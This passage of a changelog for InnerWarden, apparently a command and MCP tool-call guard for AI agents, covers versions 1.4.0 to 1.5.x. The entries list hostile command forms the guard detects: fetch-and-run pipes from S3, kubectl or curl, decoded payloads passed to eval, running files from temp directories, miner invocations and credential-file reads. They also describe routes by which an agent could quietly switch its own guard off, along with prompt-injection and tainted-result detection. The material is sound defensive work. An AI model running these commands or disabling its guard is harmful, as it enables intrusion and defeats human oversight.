  wrote (its `-C`/`-d`/`-o` directory, or the working directory), and
  running a path from there scores like the plain download-and-run (review,
  blocked for an agent). Unpacked and only listed or read stays allowed.
- **Code read from an object store, a cluster, a container or another host
  is treated as fetched.** `aws s3 cp s3://b/k - | bash`,
  `source <(aws s3 cp s3://b/k -)`, `gsutil cat`/`gcloud storage cat` piped
  to a shell, `kubectl get ... -o jsonpath=... > r.sh && sh r.sh`,
  `kubectl exec pod -- cat x | bash`, `docker run img cat x | sh`,
  `rclone cat remote:x | bash`, `scp host:/x . && bash x`,
  `rsync -a host:/x ./x && ./x`, `kubectl cp`/`docker cp` then run,
  `az storage blob download --file x && bash x` and
  `git show origin/main:x | bash` were allowed: only HTTP downloaders
  counted as a fetch. They now score like the curl form (review, blocked for
  an agent; deny when sourced or evaluated). A copy that keeps the source's
  mode (`rsync -a`, `scp -p`, `kubectl cp`, `docker cp`) counts as already
  executable. Copies nobody runs, uploads, `kubectl get -o yaml > f`,
  `kubectl exec pod -- ls`, and `kubectl`/`helm completion` stay allowed.
- **A tool's own shell setup line is no longer refused as fetched code.**
  `source <(kubectl completion bash)`, `source <(helm completion bash)`,
  `eval "$(gh completion -s bash)"`, `source <(rustup completions bash)`,
  `eval "$(pyenv init -)"`, `eval "$(direnv hook bash)"` and
  `eval "$(starship init bash)"` were denied, run directly or written into
  `~/.bashrc`: any substitution sourced or evaluated counted as fetched
  code. One installed program printing its setup, in a command that fetches
  nothing, is now allowed. A substitution that fetches, decodes, prints
  code the command wrote itself (`echo`, `printf`, a heredoc, `python -c`),
  runs a file from the working directory or a temp directory, or sits in a
  command that fetches anything is still denied
  (`source <(curl ...)`, `eval "$(curl ... | base64 -d)"`).
- **Running a file after `cd` into a temp directory is seen.**
  `cd /tmp && ./x`, `cd /dev/shm; sh p`, `pushd /var/tmp`, and a `cd` into a
  directory the same command made with `mktemp -d` were allowed: the
  temp-directory check only matched `/tmp/x` written out. The working
  directory the command moves into is now followed, so running a relative
  file from there is flagged like `/tmp/x` (review on its own, and a
  fetch-and-run there is denied). `cd /tmp && ls` or `cat x` runs nothing
  from it and stays allowed. A subshell's `cd` ends with the subshell, so
  `(cd /tmp && ls); ./build.sh` is not flagged, while `(cd /tmp && ./x)` and
  `{ cd /tmp; ./x; }` are.
- **Sourcing a downloaded file with `.` is seen.** `curl -o r.sh URL && .
  ./r.sh` was allowed while `source ./r.sh` was caught.
- **An MCP wrapper whose proxy binary is gone is not reported as guarded.**
  The agent list, the dashboard and `status` judged an MCP agent's wrapper by
  its text, so a config pointing at a removed or moved `innerwarden` read
  "guarded" while every one of its servers failed to start. It now says the
  proxy program does not exist and offers `innerwarden agents connect <name>`
  in the mode the wrappers had. Nothing is unwrapped.

### Project

- The benchmark gate holds the new cases: 245 attacks caught, every command
  attack blocked for an agent, fetch-and-runs after `cd` into a temp
  directory denied, startup-file writes charged for what they write, and 0
  of 160 ordinary commands flagged
  (including unparseable ones that only fetch or only run, `npx`/`uvx` runs
  of real packages, downloads through aria2c, axel and lwp-download that are
  not run, network one-liners that only print or save data, and `cd /tmp`
  followed by commands that run nothing from it).
- The OWASP Agentic map (`crates/agent-guard/OWASP-AGENTIC-TOP-10.md`) no
  longer says every download-and-execute and temp-dir executable is denied.
  Its ASI05 row now says what the benchmark measures: a plain fetch-and-run
  over TLS from a named host is review and blocked for an agent; no TLS, a
  bare IP, a paste or short-link host, a decoder, or fetched bytes reaching
  an interpreter by substitution, `eval` or a nested shell is deny; reverse
  shells are deny; an obfuscated payload is review and blocked for an agent;
  a temp-dir executable alone is review and not blocked for an agent. It
  also says the guard judges one command at a time, and that a clone built
  in the same command is allowed unless its source is hostile.
- The same map's other rows now say only what the code does: ASI01 counts
  27 prompt-injection patterns (it said 24) and says an injected tool result
  is a review alert, not blocked; ASI02 says non-blocking dangerous-command
  patterns are review, not deny; ASI03 names the credential signals
  Community actually emits (it listed `credential_access`, which no rule
  emits, and Active Defence's privilege-provenance signals as Community's);
  ASI10 states the measured split (destruction, tampering, miners and
  reverse shells deny; scheduled tasks and services review and blocked for
  an agent; a shell-profile write alone allowed).
- The release job fails when the `guard-vX.Y.Z` source tag is missing or
  names a different commit than the one it built.
- A test pins that the `.deb` and `.rpm` ship `/usr/bin/innerwarden` and no
  `iw` shortcut (`iw` is the Linux wireless tool's name).
- The coverage job reads its configuration again (the engine name is
  case-sensitive, so the 75% floor and the excludes were silently ignored)
  and fails if the configuration is ever rejected.
- Every dashboard journey test runs at a fixed clock, so the suite no longer
  breaks when the calendar moves past its fixtures.
- The CLI's tests are no longer answered by an `innerwarden-ctl` installed on
  the machine running them.

## 1.5.2 - 2026-10-07

### Upgrade notes: what to do

- **OpenClaw message hook: install it again, this once.**
  `innerwarden observe install`, then restart the OpenClaw gateway. The hook
  an earlier version wrote keeps running after an upgrade, and with it
  Control UI chats are recorded only after 15 minutes and without the agent's
  name. The install now also adds the reply plugin (below), and grants it the
  conversation access OpenClaw requires before a plugin can read a turn; it
  says so, and leaves alone an entry you turned off and your `plugins.allow`,
  `plugins.deny` and `plugins.enabled`. From this version on, `upgrade` brings
  the hook and the plugin up to the new version's itself (`observe refresh`).
  `innerwarden observe status` and the dashboard's Messages card say when
  either is an earlier version's, or is not what InnerWarden wrote.
- **A copy installed from the `.deb` or `.rpm` is upgraded with the package.**
  `innerwarden upgrade` refuses it and exits 2, so an unattended
  `sudo innerwarden upgrade` on such a host now fails. Use the command it
  prints (it fetches the package and its checksum into a private directory,
  checks it, then installs it), or `--yes` to replace the file anyway.
  `upgrade --check` reports on every kind of install.
- **`innerwarden uninstall` on a packaged copy** removes the hooks, the
  configuration and the `iw` / `iw-guard` shortcuts, leaves the binary to
  `sudo apt remove innerwarden` or `sudo dnf remove innerwarden`, and exits 1
  with "partly removed" until that is done.
- **`innerwarden uninstall` removes only the installer's copy.** A binary
  the installer did not lay down (installed with `cargo install`, with Scoop,
  or a copy another program keeps for itself) is now left where it is, with
  the command that removes it where there is one, and the run exits 1 with
  "partly removed". After uninstalling a cargo or Scoop copy, finish with
  `cargo uninstall innerwarden` or `scoop uninstall innerwarden`.
- **Reconnect MCP agents to have them named.** `innerwarden agents connect`
  now writes `--label` and `--agent` into each MCP wrapper, so its decisions
  are recorded under the session `mcp:<agent>` instead of `mcp:innerwarden`.
  Run it again for wrappers an earlier version wrote; history recorded before
  that stays under the old session.

### Changed

- **A Control UI ask is recorded with how the turn ended.** OpenClaw reports
  no reply from its Control UI chat to hooks, so an ask made there was
  recorded after two minutes with the outcome not seen. `observe install`
  now adds an OpenClaw plugin, `innerwarden-replies`, that reads the end of
  each Control UI turn a person started (OpenClaw's typed `agent_end` hook)
  and reports only its shape, a tool call, a reply, or neither, to the new
  `innerwarden observe ended`. That closes the ask whose message started the
  turn, and no other: a turn that replied with no tool call is recorded as
  `undetermined` with `decider_basis: replied_without_tool_call` (the agent
  ran nothing; the plugin never reads the words, so whether it declined is
  not seen); one that called a tool is `undetermined`, `tool_call_in_turn`,
  because a tool the guard does not screen leaves nothing in its record, and
  a reply after it does not show the agent declined; one that ended with
  nothing said is `undetermined`, `turn_ended_without_reply`. A heartbeat or
  cron turn never closes an ask. A turn holding a message in a shape the
  plugin does not know is not reported, unless a tool call it recognises
  makes it `tool_call_in_turn`, and the ask is recorded as not seen. Where
  the plugin runs, the message hook's two-minute timer leaves an ask to the
  end of its turn (at most 15 minutes), so a long turn is not recorded as
  "this chat does not report your agent's reply", and what the guard
  recorded late in it is in the record. The plugin reads Control UI turns
  only.
  The gateway logs the plugin as one it cannot verify, because it was not
  installed through `openclaw plugins install`.
- **A reply is no longer read as the model declining.** `observe reply`
  recorded a reply with nothing the guard screens in its window as
  `model_refused`, and the dashboard said "Your agent declined on its own".
  The reply's words are never read, and a tool the guard does not screen
  (OpenClaw's own exec) leaves nothing in its record, so an ask the agent
  carried out with such a tool, or answered by doing what was asked in
  words, read the same. Such a reply is now `undetermined`, with
  `decider_basis: no_screened_execution_recorded_in_window`, and the
  dashboard says the agent replied and nothing the guard screens ran, under
  the outcome "Answered". Records an earlier version wrote that way read the
  same. `model_refused` is written only when a caller states it
  (`observe reply --decider`).
- **`upgrade` refreshes what `observe install` wrote.** After the binary is
  replaced, the new binary's `innerwarden observe refresh` replaces the
  message hook's and the reply plugin's files with the new version's where
  they are exactly what an earlier release wrote. A file somebody changed is
  left as it is and named, nothing that was not installed is added, and the
  gateway is never restarted: the upgrade says to restart it.
- **The MCP proxy ends with its session.** When the client closes, the proxy
  relays the server's last output for 3 s, then stops the server: SIGTERM to
  its whole process group, SIGKILL 1 s later, so a server started through
  `npx`, `uvx` or `sh -c` is stopped with its launcher.
- **The MCP loop breaker holds one call for one window.** An identical tool
  call made more than 3 times within 60 s is refused (guard) or flagged
  (advisory), that call only, and the refusal says when it is accepted again.
  The cost ceiling is gone. Library users: `innerwarden_agent_guard::breaker`'s
  `BreakerConfig` and `Breaker::record` changed.
- **Conversation records claim less, and say why.** `guard_denied` is recorded
  only for an observed reply and an enforce-mode refusal on a line naming the
  agent that was asked and the session the ask arrived in. A refusal of the
  same agent in another conversation, or under the MCP proxy's own session
  (how OpenClaw is guarded), is recorded as `undetermined` with
  `decider_basis: guard_block_recorded_in_window`; it used to stamp whatever
  ask was waiting `guard_denied`, `enforced: true`. A monitor-mode
  `would_block` in the window is recorded as `undetermined` with
  `decider_basis: flagged_action_ran_in_window`, never as a refusal or as the
  model declining. `guard.attempt` gains `agent` and
  the bases `next_message_before_reply`, `channel_reports_no_reply`,
  `pending_limit_reached`, `pending_state_unavailable` and
  `flagged_action_ran_in_window`; `guard.blocked` gains `agent`.
- **A guard event file that cannot be written is an outage.** A link, a second
  name, something that is not a plain file, or a file this account cannot
  append to, at `guard-events.jsonl` or `record-health.json`, is reported by
  `innerwarden graph` and the dashboard with the fix, instead of dropping lines
  silently.

### Fixed

- **`uninstall` no longer deletes a copy it did not install.** It decided
  from npm, the `.deb`/`.rpm` database and whether the file could be deleted,
  and as root every file can be, so `sudo innerwarden uninstall` run from a
  copy another program keeps for itself deleted it. The binary is now removed
  only when it is the installer's: named `innerwarden`, `iw` or `iw-guard`,
  and either in the installer's directory for this account (`~/.local/bin`,
  or `%LOCALAPPDATA%\Programs\InnerWarden` on Windows) or with an `iw` or
  `iw-guard` beside it that links to it or is a copy of it. Anything else is
  kept and named, and the hooks and configuration are still removed.
- **`uninstall --dry-run` writes nothing.** The preview found out whether the
  binary could be deleted by creating and deleting a file beside it. Both the
  preview and the run now read that from the file system's own permission
  check, without writing.
- **`upgrade` refreshes the installer's `iw` and `iw-guard` copies.** Where
  the shell installer cannot make a link it copies the binary instead, and on
  Linux and macOS `upgrade` replaced only `innerwarden`, so `iw` went on
  running the build first installed, and `uninstall` then kept both copies as
  another program's. A copy is now replaced with the binary when it is this
  build or any earlier one (recognised by the release key every build since
  1.1.0 carries, without running it), and `uninstall` removes such a copy. A
  link is left a link, and a file that is not InnerWarden is not touched.
- **`upgrade` never writes through a link at its staging name.** The new
  binary is staged beside the old one, and a link planted under that name, in
  a directory another account can write, made `sudo innerwarden upgrade` write
  the release (and its first check, an empty file) over whatever the link
  pointed at. Whatever is at the staging name is now removed first and the
  file is created afresh.
- **Removing one agent's hook no longer prints `rm <path>`.** `innerwarden
  uninstall <agent>` ended by handing out a bare `rm` of whatever copy was
  running, an npm or package copy included. It now points at the full
  `innerwarden uninstall`, which decides whether the binary is its to remove.
- **A question about a miner is not an attack attempt.** The command rules
  refuse a miner binary wherever its name appears, so a message such as "how
  do I remove xmrig from this box?" was recorded as a conversation attempt,
  deny 40. A name that is only talked about is now taken out before the rules
  read the message: a plain word the sentence acts on right before it
  ("remove xmrig", "kill the xmrig process", "we found minerd") or asks about
  in the clause that holds it ("how do I remove xmrig", "is xmrig running"),
  and `t-rex` unless the message is about mining. A message that asks for
  anything, gives the miner as a command (`nohup xmrig`, `xmrig -o ...`), or
  has a defence word only elsewhere in the sentence ("configure xmrig and
  monitor the hashrate") is read as before. What is no longer recorded: a
  request with no request verb, phrased as a question about the miner ("what
  if xmrig ran on every core?") or with a defence or report word right
  before its name ("now that we found xmrig, keep it going"). The command
  such an ask leads to is still screened: a miner in a command an agent runs
  is still refused.
- **A held lock no longer holds back the hook's verdict.** The hook records
  each decision before it answers, and one of the locks that write takes was
  waited for with no time limit, so any account able to open that lock (the
  guarded agent's own included) could keep the hook from answering at all.
  Every lock the record takes is now waited for at most 100 ms: the verdict is
  returned as normal, and the skipped record is reported as a recording
  outage, `graph_lock_timeout`. Agent configuration writes give up after 2 s
  and say which lock was held, and so does the agent-policy lock
  (`~/.config/innerwarden/agents.lock`) after 5 s: `enforce`, `dry-run`,
  `agents connect` and `disconnect`, `setup`, `upgrade`'s rewiring and the
  dashboard's auto-connect all take it first, and a holder that never let go
  kept each of them waiting for good. `innerwarden observe` gives up after 1 s, and
  an ask it could not hold is recorded at once with its outcome unknown.
- **One large tool result no longer clears what the MCP proxy remembers.**
  The proxy keeps the long values of each tool result so that a later call
  carrying one is flagged (`AG-TAINT`). A single large result, such as an
  image read or a file of many short words, used to push out every value kept
  before it. The newest results are now kept whole; each older one keeps a
  sample of up to 4 KiB, its network destinations (URLs, e-mail addresses,
  `host:port`) first, then the rest drawn by a key chosen per proxy; a value
  over 256 bytes is kept by its start, which still matches a call that
  carries all of it. The store stays bounded, at about 1.1 MiB per proxy.
  What a result's author still decides is how much of their own result
  competes for its share: once the store is full, the next maximal result
  the agent reads cuts a result to its share, and a page padded with other
  destinations keeps only some of them. A value is found by its hash, so a
  session that lists thousands of names under one directory no longer slows
  every message the proxy relays; the search of one call is bounded, and a
  call whose arguments cannot be checked in that bound is refused
  (`AG-TAINT`) rather than passed unchecked.
- **Each MCP proxy uses about half the memory.** A proxy compiled every rule
  in the shipped corpus as it started, about 47 MB before it had screened a
  message, half of it rules for model prompts that a proxy never applies.
  Each rule is now compiled the first time something it applies to is
  screened, before that first verdict is given: a proxy starts at about 6 MB
  and, once tool calls and results have passed through it, holds about 25 MB
  where it held about 52 MB (Linux x86_64). The verdicts are unchanged.
- **The MCP proxy no longer refuses every `write_file`.** ATR-2026-040 matched
  the tool's name, so in guard mode (the proxy's default) every write through
  a filesystem server was refused, an ordinary one inside its allowed
  directories included, while the same server's `edit_file` and `move_file`
  were not checked at all. The rule no longer looks at the name. A tool call
  that may change a file granting privilege or a login, holding code that
  runs as root, or carrying the guard itself, is refused instead
  (`AG-PRIV-WRITE`), whichever tool makes it and however the path is spelled
  (`/etc//sudoers`, `/tmp/../etc/cron.d/x`, `/private/etc/...`, `file://`):
  the sudo, doas and polkit rules, PAM, accounts and groups, SSH keys and
  server settings, root's home, the dynamic linker's preload list, system
  cron jobs and logrotate, boot services and systemd's defaults, the login
  scripts every account runs (`/etc/profile`, `/etc/profile.d`,
  `/etc/bash.bashrc`, `/etc/environment`, ...), network dispatcher scripts,
  udev and kernel module rules, kernel settings (`/etc/sysctl.d`), the
  package manager's hooks and install scripts, the system's programs and
  libraries, and the guard's own wiring: the agent settings that carry its
  hook (`.claude/settings.json`), every MCP configuration it wraps
  (`.claude.json`, a project's `.mcp.json`, `.cursor/mcp.json`,
  `.codex/config.toml`, `.gemini/settings.json`, `openclaw.json`), the
  OpenClaw hook and plugin `observe install` lays down, and its own
  configuration (`~/.config/innerwarden`, `/etc/innerwarden`,
  `/var/lib/innerwarden`). Only a path where the call writes (an argument
  such as `path`, `source`, `destination`, `file`) is judged against every
  one of these; a single path anywhere else (an argv entry, an unusual
  argument name) is judged against all but the system's programs, and a
  sentence, a search query or a command line is not taken for a target. The
  filesystem server's read-only tools, and any tool its server declares
  read-only (`readOnlyHint`), may name these files. What is left open: a
  write tool whose target argument has an unusual name is not held to the
  system's programs; a relative path (and `~/`) is held only to what is the
  same in every directory (`.ssh`, the agent settings), so `etc/sudoers.d/x`
  sent to a server working in `/` is not judged; Windows paths are not
  judged; links are not followed; and the configuration of another program
  that runs as root (a web server's, a container runtime's) is left to the
  other rules.
- **`innerwarden agents` and `status` report the mode each MCP proxy runs in.**
  The mode was guessed by searching the agent's configuration for the words
  `advisory`, `warn`, `guard` and `kill` anywhere in it, so a log level or a
  server's own argument could decide it, and a wrapper set to
  `--mode=advisory` beside any other `"guard"` was listed as enforce while it
  only recorded. Each wrapper's arguments are now read the way the proxy reads
  them, the way the dashboard already did, and a flag's value is never taken
  for the mode (`--label --mode=guard` is a label). A wrapper whose last
  option before `--` is a flag waiting for its value is listed as not guarded:
  the proxy takes that `--` as the value and runs the options written after
  it. A wrapper whose proxy refuses one of its words (`--verbose`) exits
  before its server starts, and is listed as not guarded. Only a command
  named `innerwarden`, `iw` or `iw-guard` is taken for the guard: any name
  that began with `innerwarden` counted, so a script under such a name was
  listed as the guard in enforce mode while it ran the server unscreened.
  Such a server is now listed as not guarded, and connecting the agent wraps
  it in the real proxy. The configuration is read, not the binary: a program
  written under one of the guard's own names is still taken for it. A
  generic MCP client now shows the mode of its own configuration: it showed
  none, and one kept in `~/.claude/` showed Claude Code's.
- **A loop-breaker finding names the risks a loop is.** `AG-ASI09-BREAKER`
  carried no OWASP Agentic class, so its case read "OWASP Agentic: none",
  and its id points at ASI09, human-agent trust exploitation, which a loop is
  not. It now names ASI02 (tool misuse and exploitation) and ASI08
  (cascading failures) in its record and on its case. The id is unchanged,
  so an alert rule written against it keeps matching.

## 1.5.1 - 2026-09-30

### Fixed

- **A hook whose binary is gone is no longer "on".** `status`, `agents` and the
  dashboard now say so, name the missing path and the `innerwarden install`
  that fixes it. A week-old record no longer proves commands reach the guard,
  and auto-connect logs a change once, not every minute.
- **Auto-connect never writes a hook naming a binary that is gone.** After an
  in-place upgrade on Linux, or once a build is cleaned, the dashboard's
  background setup could point a hook at a path that no longer runs. It now
  writes nothing and says once that the dashboard needs a restart.

## 1.5.0 - 2026-09-30

### Added

- **A dashboard you can read at a glance.** `innerwarden dashboard` now opens
  on five pages in the same design as the full product: Overview (what your
  agents did, messages sent to your agent, and what this machine does not
  watch), Protection (what Community covers here, with what it refused for
  you since the guard's log began), Cases, Agents and Tokens.
- **Cases.** Every command or tool call the guard flagged is a case with three
  answers: what happened, what InnerWarden did (seen, decided, enforced,
  verified), and what you can do, as the exact `innerwarden` command. Runs of
  one reason fold into one line; filters and links live in the address.
- **An honest path to Active Defence.** At most one offer per page, tied to
  the case on screen, dismissible, never a lock or a blur. Where Active
  Defence is installed, the offer is one line saying so.

### Changed

- **Destroying the host's audit trail is HIGH**, not MEDIUM, and a denied
  secret read is no longer MEDIUM.
- **Counts say what they count.** One timestamp format, one count per
  session on every screen, and a partial read says "at least N".

### Fixed

- **rustls 0.23.45** closes RUSTSEC-2026-0285.
- **The vendored ATR rules carry their MIT notice.**

## 1.4.9 - 2026-09-08

### Fixed

- **Windows: `innerwarden upgrade` now replaces the running binary.** It
  renamed the new file over the running `innerwarden.exe`, which Windows
  refuses (`Access is denied`), and then advised `sudo innerwarden upgrade`.
  The running image is now parked beside itself, the new one lands in its
  place, and the installer's `iw.exe` / `iw-guard.exe` copies are refreshed
  too. The advice on Windows names the real causes: another InnerWarden
  process, or a folder that needs an elevated PowerShell.

## 1.4.8 - 2026-09-08

### Fixed

- **The hook no longer lets a tool call it cannot read pass in silence.** Fed an
  empty stdin, non-JSON, or a shell tool call with no command string, the hook
  exited 0 and said nothing, so a payload shape it did not understand (an agent
  update, an encoding problem) would have let every command run unscreened. In
  enforce it now refuses such a call (exit 2, reason on stderr); in monitor it
  says the call was not screened (exit 1). Well-formed calls for tools that
  carry no command (Read, Edit) still pass untouched.

## 1.4.7 - 2026-09-08

### Fixed

- **Windows: the binary now starts on a stock machine.** `innerwarden.exe`
  imported `vcruntime140.dll`, which a fresh Windows without the Visual C++
  redistributable does not have; the installer said "Done" and the first
  command died with `STATUS_DLL_NOT_FOUND`. The C runtime is now linked in
  (`+crt-static`) and the release build fails if the exe still imports it.
- **Windows: the install command names `www.innerwarden.com`.** Windows
  PowerShell 5.1 does not follow the apex's 308 redirect; PowerShell 7 does,
  which is why the runners never saw it.

## 1.4.6 - 2026-09-08

Two things a new user meets in the first hour on a stock Ubuntu 24.04 host,
found by installing the way the site says to and running each command in
`--help`.

### Fixed

- **`innerwarden contain` on Ubuntu 24.04.** The jail died with
  `bwrap: setting up uid map: Permission denied`. The kernel there restricts
  unprivileged user namespaces (`kernel.apparmor_restrict_unprivileged_userns`)
  and the image ships no AppArmor profile for `bwrap`. `contain` now checks
  both before building the jail and, when it cannot, prints the profile that
  grants `bwrap` a user namespace and the `apparmor_parser` line to load it,
  then runs nothing. The sysctl stays as it was.
- **`innerwarden upgrade` on an up-to-date host** fetched the published
  binary, replaced identical bytes and reported "Upgrade complete". It now
  reads the manifest first and stops with "Already on the latest build", as
  `upgrade --check` already did. `--yes` still replaces the file.

## 1.4.5 - 2026-08-30

We ran the product the way a bank's security team would: 764 realistic commands,
built as nine independent batches and deliberately mixed. 310 that must be
refused, 357 that must run, 97 judgement calls. The benign half is the larger one
on purpose, because a guard that blocks real work gets switched off in week two.

                       before    after
    attacks blocked     48.7%    75.2%
    attacks caught      51.0%    78.7%
    ordinary work       96.6%    98.6%
    hard false positives    7        0

### Added

- **The guard now has a memory.** A value that arrives in a tool result and
  reappears as an argument later is the attack a stateless screener cannot see,
  because the second command is not wrong; its origin is. A `PostToolUse` hook
  carries results in, the session remembers what they contained for 30 minutes,
  and a command carrying one is held for review with the value and the source
  tool named. It never lowers a verdict: a command already refused stays refused.

  `innerwarden upgrade` now reconciles the hooks it wrote, so an existing
  install gets the observation half rather than a build that has the defence and
  a configuration that never invokes it.

- Detection for seven families that previously scored zero: cloud control-plane
  actions (audit trail, threat detection, IAM grants, public buckets, key
  deletion), data destruction, anti-forensics, persistence installs, Kubernetes
  escapes, untrusted software sources, and local credential stores and kernel
  hardening knobs. Every family ships its ordinary neighbours as pinned
  negatives, so `terraform plan`, `kubectl get`, `crontab -l`, `chmod 755` and
  `journalctl -u` stay untouched.

- Certificate verification being switched off is now visible: `--trusted-host`,
  `GIT_SSL_NO_VERIFY`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `curl -k` and the rest.

### Fixed

- **An agent could switch its own guard off.** A wildcard force-allow,
  `dry-run`, `mute`, and deleting or rewriting the hook configuration all
  returned `allow` at risk 0, while the loud routes were already refused.
  Confirmed by effect: with a wildcard allow in place the hook returned exit 0
  for a command it refuses a second earlier. Every quiet route now denies, and
  reading the configuration still does not.

- Twelve false positives, collapsing into four rules. `eval "$(...)"` alone was
  four of them and fires on `kubectl completion`, `direnv hook` and
  `ssh-agent -s`. Also IMDSv2's token handshake, which is the hardened path AWS
  tells people to use; `shred` of a runtime token, where refusing teaches people
  to leave it on disk; `/etc/ssl/certs/*.pem`, which is public by definition;
  and `.env.example`, which is a committed template.

### Performance

- The hook is a one-shot process, so every tool call pays to compile whatever
  regexes it touches. A literal gate now decides each family before a single
  regex is built, and normalization is lazy. Measured over 40 invocations
  against 1.4.4: **5.45s to 4.00s**, with detection unchanged.

## 1.4.4 - 2026-08-30

The dashboard opened with five counters and left the arithmetic to the reader,
and the graph behind it was quietly losing most of what it recorded.

### Fixed

- **The graph dropped 88% of the record.** `drop_oldest` selects the oldest
  nodes, a session anchor is always older than every command under it, so the
  first prune to reach the anchor removed it and `retain` then removed every
  `ran` edge that pointed at it. The commands were still stored and nothing
  could reach them. Pruning now keeps session anchors, `cases_page` recovers
  commands whose edge is gone by their `cmd:{session}:` prefix, and a session
  whose anchor was pruned is rebuilt from the ids that survive.

  Measured on one real store before and after: activity total 1,951 to 15,707,
  sessions 4 to 6, and the needs-review filter 6 to 136. Nothing new was
  recorded; that is all record that was already on disk and unreachable.

- **The screen did not answer the question people open it with.** A new
  headline computes the conclusion instead of printing counters: whether
  anything needs the reader, and what to do about it. Monitor mode is reported
  as the choice it is rather than as a failure, because calling it a fault
  pushes people to enforce before they are ready.

- **Evidence moved behind a switch instead of shouting.** "Configured, not
  verified", "Authority unknown", "Partial evidence" and the rest were each
  true and together read as a product that does not know what it is doing. They
  now live behind **Show technical detail**, off by default and persisted. The
  line that is not crossed: a good state may hide its provenance, a bad one may
  never hide its existence. Queued work, failures and hosts needing attention
  stay visible in both registers, and there is a test that refuses "Protected"
  while anything is queued.

- **A session was headlined by its own UUID.** The list read as four
  indistinguishable hex strings, one of which was the session the reader was
  sitting in. The heading is now the time range the run covers; the id stays on
  the card for correlating with a log.

- Hidden technical markup is not mounted rather than hidden with CSS, and
  nothing extra is fetched for the technical register, so the switch costs
  nothing while it is off.

## 1.4.3 - 2026-08-24

Three things the product said that were not true, all found by walking a real
install on a clean machine. None of them let an attack through; all three cost a
new user their first ten minutes, which for a security tool is worse.

### Fixed

- `innerwarden uninstall` said "removed" over a machine it had half-uninstalled.
  Without root against an npm install it destroyed the hook, the config
  directory and the API key first, then failed to unlink the binary, then
  printed a success line and exited 0. The next `innerwarden` call answered
  "linux-x64 IS supported, but its binary is not installed", so the product
  reported itself broken one command after reporting success.

  The remedy it offered was wrong twice: `rm <path>` needs exactly the root the
  run had just proven it did not have, and on an npm copy it is the move this
  crate already documents as wrong, because npm owns the `innerwarden` and `iw`
  launchers too. `upgrade` has consulted `managed_by` before acting since 1.4.0;
  `uninstall` never did.

  It now decides before it destroys. An npm-managed copy is left to
  `npm uninstall -g innerwarden`, which removes the binary, both launchers and
  npm's record of them. A direct install that cannot be written to says so up
  front, while the machine is still intact. Anything left behind is reported as
  left behind and exits non-zero. `--dry-run` previews the same decision, rather
  than listing a path the real run must not touch.

- The npm launcher's recovery instruction was the command that fails. When the
  platform binary is missing it is read at the exact moment the reader has
  nothing working, and it said `npm uninstall -g innerwarden && npm install -g
  innerwarden`. On a distro-packaged Node, npm's global prefix is
  `/usr/local/lib/node_modules` and root-owned, so on Linux that exits EACCES.
  It now leads with the installer that needs no root, per platform, and still
  offers npm with the sudo requirement stated.

  The test covering that message asserted it contained
  `npm install -g innerwarden`, which is a substring of the very command being
  handed out. It passed before the fix and would have passed after it, either
  way. It has been replaced rather than added to.

- `innerwarden -v` answered "unknown command `-v`" and then printed the whole
  help. `--version`, `-V` and `version` all worked; the one short form people
  actually type was the one missing, and the failure path buried its own reason
  under 61 lines of usage that wrap to 88 on an 80-column terminal. `-v` now
  answers, and an unrecognised token gets its reason plus a pointer to `--help`
  instead of the manual. `--help` itself is unchanged.

## 1.4.2 - 2026-08-24

Setting up Telegram alerts is now something the wizard does, rather than
something it asks you to go and do elsewhere.

### Fixed

- The setup wizard lost the answer to its own question. Answering **yes** to
  "Get notified when a command is flagged?" led to a channel picker where
  pressing ENTER selected nothing, and the wizard accepted the empty result,
  printed a note that read like an optional aside, and moved on. Nothing was
  written to disk. Someone who asked to be notified was not notified and was
  never told.

  Telegram now starts ticked, so ENTER alone does the obvious thing. An empty
  selection is explained once (SPACE toggles) and asked again. If nothing is
  chosen the wizard says **alerts are OFF** instead of implying success, and the
  same applies when a channel is picked but left blank. Both recovery lines now
  name the Telegram flags rather than suggesting a Slack webhook regardless of
  what was asked for.

### Added

- The wizard fetches your Telegram chat id instead of demanding it. It used to
  say "then get your chat id" and offer no way to get one, so finishing meant
  leaving the wizard to call the Telegram API and read JSON by hand. It now asks
  `getUpdates` and reports the id it found. A bot nobody has messaged yet has no
  chat to reply to, which is the normal state seconds after @BotFather hands over
  a token, so that case is explained and retried rather than reported as a
  failure. A rejected token says it was rejected. Typing the id by hand stays
  available throughout: an automatic step that can fail must not become the only
  way through.

## 1.4.1 - 2026-08-24

Three places the product asserted one thing and behaved otherwise. None let an
attack through; all three cost a new user time or trust, which is worse for a
security tool than a missing feature.

### Fixed

- `innerwarden notify --slack-webhook <url> --test` tested the wrong channel. It
  planned the test against the configuration from BEFORE the write, so on a
  fresh config it sent nothing and said nothing, and on a host that already had
  a channel it tested the OLD one and printed a success line for a channel it
  had never contacted. Setting a channel and testing it in one command is the
  obvious thing to do, `--help` suggests it, and the setup wizard does it.

  The test covering this was named `..._fires_the_just_set_channel` and asserted
  that the channel already in the file fired, not the one just set. The name
  promised the fix and the assertion pinned the bug.

- `innerwarden status` always reported the local dashboard as not running. Two
  constants were both called `DEFAULT_BIND`, in different modules, with
  different ports, and the status probe used the `serve` one to look for a
  dashboard that binds the other. The first command written for beginners was
  wrong about the second thing it says.

- `innerwarden uninstall` left every non-Claude agent calling a binary that no
  longer existed. It removed the Claude Code hook only, while Cursor, Codex and
  Gemini are wired by writing this binary's absolute path into their MCP config,
  and then it deleted the binary. `innerwarden agents disconnect`, the command
  that would have fixed it, went with it. Uninstall now unwires every agent
  first, through the same entry point `agents disconnect --all` uses.

- The npm launcher told supported platforms they were unsupported. After an
  uninstall (or an install with `--ignore-scripts`) the launcher survives
  without its binary and reported "no prebuilt binary for linux-x64" one line
  before listing linux and x64 as supported. It now distinguishes a missing
  binary on a published platform from a platform that has no build, and names
  the reinstall.

## 1.4.0 - 2026-08-23

The first ten minutes. A new user could install this, follow what it printed,
and end up unprotected without an error anywhere.

A minor rather than a patch because `upgrade` gained exit codes and the bare
`innerwarden` command prints something different on a machine with no config.

### Fixed

- `cat ~/.aws/credentials` was a review, not a deny, while `cat deploy.pem` was
  a deny. The hard list was keyed on file EXTENSION rather than on what the file
  holds, and a `.pem` is frequently a public certificate. The credential file is
  now scored as one; `~/.aws/config` beside it stays a review, because region
  and output settings are read legitimately and denying them was never the
  intent.

- `innerwarden allow --help` wrote the literal string `--help` into the
  guardrail's own bypass list and printed success. `check "--help"` then returned
  ALLOW with `[suppressed: allow --help]`. `mute --help` was worse: it lands in
  mute categories, and a muted category suppresses every rule in it against every
  command. `setup --help` ran the wizard.

  Help is now answered before dispatch for all 24 subcommands. `check` keeps
  screening: its argument IS the command being examined, so `--help` counts as
